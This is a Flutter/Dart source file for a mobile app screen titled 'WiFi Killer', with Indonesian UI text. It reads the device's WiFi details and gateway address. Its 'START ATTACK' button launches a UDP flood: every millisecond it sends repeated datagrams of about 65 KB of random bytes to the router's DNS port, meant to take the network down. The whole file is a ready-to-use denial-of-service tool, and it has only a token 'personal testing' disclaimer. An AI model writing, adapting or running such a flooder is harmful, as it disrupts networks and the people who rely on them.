import 'dart:async';
import '../../core/widgets/nebula_holo_ui.dart';
import '../../core/theme/app_theme.dart';
import 'dart:io';
import 'dart:math';
import 'package:flutter/material.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:network_info_plus/network_info_plus.dart';

class WifiKillerPage extends StatefulWidget {
  const WifiKillerPage({super.key});

  @override
  State<WifiKillerPage> createState() => _WifiKillerPageState();
}

class _WifiKillerPageState extends State<WifiKillerPage> {
  String ssid = "-";
  String ip = "-";
  String frequency = "-";
  String routerIp = "-";
  bool isKilling = false;
  Timer? _loopTimer;

  // ─── X-ONXY THEME ──────────────────────────────────────────────────────────
  final Color bgDark = AppThemeController.current.surface;  // biru muda lembut
  final Color cardDark = AppThemeController.current.card;  // putih
  final Color primaryCyan = AppThemeController.current.primary;  // biru tua accent
  final Color accentCyan = AppThemeController.current.accentBlue;  // biru cerah
  final Color primaryWhite = AppThemeController.current.text;  // hitam 87%
  final Color textGrey = AppThemeController.current.muted;  // hitam 54%
  final Color textDim = AppThemeController.current.muted.withOpacity(.70);  // hitam 38%

  // Gradients
  final LinearGradient cyanGradient = LinearGradient(
    colors: [AppThemeController.current.primary, AppThemeController.current.accentBlue],
    begin: Alignment.topLeft,
    end: Alignment.bottomRight,
  );

  @override
  void initState() {
    super.initState();
    _loadWifiInfo();
  }

  Future<void> _loadWifiInfo() async {
    final info = NetworkInfo();

    final status = await Permission.locationWhenInUse.request();
    if (!status.isGranted) {
      _showAlert("Permission Denied", "Akses lokasi diperlukan untuk membaca info WiFi.");
      return;
    }

    try {
      final name = await info.getWifiName();
      final ipAddr = await info.getWifiIP();
      final gateway = await info.getWifiGatewayIP();

      setState(() {
        ssid = name ?? "-";
        ip = ipAddr ?? "-";
        routerIp = gateway ?? "-";
        frequency = "-";
      });

      print("Router IP: $routerIp");
    } catch (e) {
      setState(() {
        ssid = ip = frequency = routerIp = "Error";
      });
    }
  }

  void _startFlood() {
    if (routerIp == "-" || routerIp == "Error") {
      _showAlert("❌ Error", "Router IP tidak tersedia.");
      return;
    }

    setState(() => isKilling = true);
    _showAlert("✅ Started", "WiFi Killer!\nStop Manually.");

    const targetPort = 53;
    final List<int> payload = List<int>.generate(65495, (_) => Random().nextInt(256));

    _loopTimer = Timer.periodic(Duration(milliseconds: 1), (_) async {
      try {
        for (int i = 0; i < 2; i++) {
          final socket = await RawDatagramSocket.bind(InternetAddress.anyIPv4, 0);
          for (int j = 0; j < 9; j++) {
            socket.send(payload, InternetAddress(routerIp), targetPort);
          }
          socket.close();
        }
      } catch (_) {}
    });
  }

  void _stopFlood() {
    setState(() => isKilling = false);
    _loopTimer?.cancel();
    _loopTimer = null;
    _showAlert("🛑 Stopped", "WiFi flood attack dihentikan.");
  }

  void _showAlert(String title, String message) {
    showDialog(
      context: context,
      builder: (_) => AlertDialog(
        backgroundColor: cardDark,
        shape: RoundedRectangleBorder(
          borderRadius: BorderRadius.circular(20),
          side: BorderSide(color: accentCyan.withOpacity(0.3)),
        ),
        title: Text(
          title,
          style: TextStyle(
            color: accentCyan,
            fontSize: 18,
            fontWeight: FontWeight.bold,
            fontFamily: 'Astral',
          ),
        ),
        content: Text(
          message,
          style: TextStyle(
            color: primaryWhite,
            fontSize: 16,
            fontFamily: 'Astral',
          ),
        ),
        actions: [
          Center(
            child: Container(
              decoration: BoxDecoration(
                color: primaryCyan.withOpacity(0.15),
                borderRadius: BorderRadius.circular(12),
                border: Border.all(color: accentCyan.withOpacity(0.3)),
              ),
              child: TextButton(
                onPressed: () => Navigator.pop(context),
                child: Text("OK", style: TextStyle(color: accentCyan, fontWeight: FontWeight.bold, fontFamily: 'Astral')),
              ),
            ),
          ),
        ],
      ),
    );
  }

  Widget _infoRow(String label, String value) {
    return Padding(
      padding: const EdgeInsets.symmetric(vertical: 4),
      child: Row(
        children: [
          Text("$label: ", style: TextStyle(color: textGrey, fontWeight: FontWeight.bold, fontFamily: 'Astral')),
          Expanded(child: Text(value, style: TextStyle(color: primaryWhite, fontFamily: 'Astral'))),
        ],
      ),
    );
  }

  @override
  void dispose() {
    _stopFlood();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: Colors.transparent,
      appBar: AppBar(
        backgroundColor: cardDark,
        iconTheme: IconThemeData(color: primaryWhite),
        title: Text("WiFi Killer", style: TextStyle(fontFamily: 'Astral', color: primaryWhite)),
        elevation: 0,
      ),
      body: NebulaPageBody(child: Padding(
        padding: const EdgeInsets.all(25),
        child: Column(
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            Text(
              "Network Analysis",
              style: TextStyle(
                color: accentCyan,
                fontSize: 22,
                fontWeight: FontWeight.bold,
                fontFamily: 'Astral',
              ),
            ),
            const SizedBox(height: 10),
            Text(
              "Feature ini mampu mematikan jaringan WiFi yang anda sambung.\n⚠️ Gunakan hanya untuk testing pribadi.",
              style: TextStyle(color: textGrey, fontSize: 14, fontFamily: 'Astral'),
            ),
            const SizedBox(height: 20),

            Container(
              decoration: BoxDecoration(
                color: cardDark,
                borderRadius: BorderRadius.circular(16),
                border: Border.all(color: primaryCyan.withOpacity(0.3)),
                boxShadow: [
                  BoxShadow(
                    color: primaryCyan.withOpacity(0.1),
                    blurRadius: 10,
                    offset: Offset(0, 5),
                  ),
                ],
              ),
              padding: const EdgeInsets.all(20),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  _infoRow("SSID", ssid),
                  _infoRow("IP Address", ip),
                  _infoRow("Frequency", "$frequency MHz"),
                  _infoRow("Router IP", routerIp),
                ],
              ),
            ),

            const SizedBox(height: 40),

            Center(
              child: Container(
                height: 60,
                width: double.infinity,
                decoration: BoxDecoration(
                  gradient: isKilling ? null : cyanGradient,
                  color: isKilling ? Colors.grey.shade400 : null,
                  borderRadius: BorderRadius.circular(25),
                  boxShadow: [
                    BoxShadow(
                      color: isKilling ? Colors.transparent : primaryCyan.withOpacity(0.4),
                      blurRadius: 15,
                      offset: Offset(0, 5),
                    ),
                  ],
                ),
                child: ElevatedButton.icon(
                  onPressed: isKilling ? _stopFlood : _startFlood,
                  style: ElevatedButton.styleFrom(
                    backgroundColor: Colors.transparent,
                    shadowColor: Colors.transparent,
                    shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(25)),
                  ),
                  icon: Icon(isKilling ? Icons.stop : Icons.wifi_off, color: Colors.white, size: 24),
                  label: Text(
                    isKilling ? "STOP ATTACK" : "START ATTACK",
                    style: TextStyle(fontSize: 16, letterSpacing: 2, fontFamily: 'Astral', color: Colors.white, fontWeight: FontWeight.bold),
                  ),
                ),
              ),
            ),

            const SizedBox(height: 20),

            if (isKilling)
              Center(
                child: Column(
                  children: [
                    CircularProgressIndicator(color: accentCyan),
                    SizedBox(height: 10),
                    Text(
                      "Sending Packets...",
                      style: TextStyle(color: accentCyan, fontFamily: 'Astral'),
                    ),
                  ],
                ),
              ),
          ],
        ),
      )),
    );
  }
}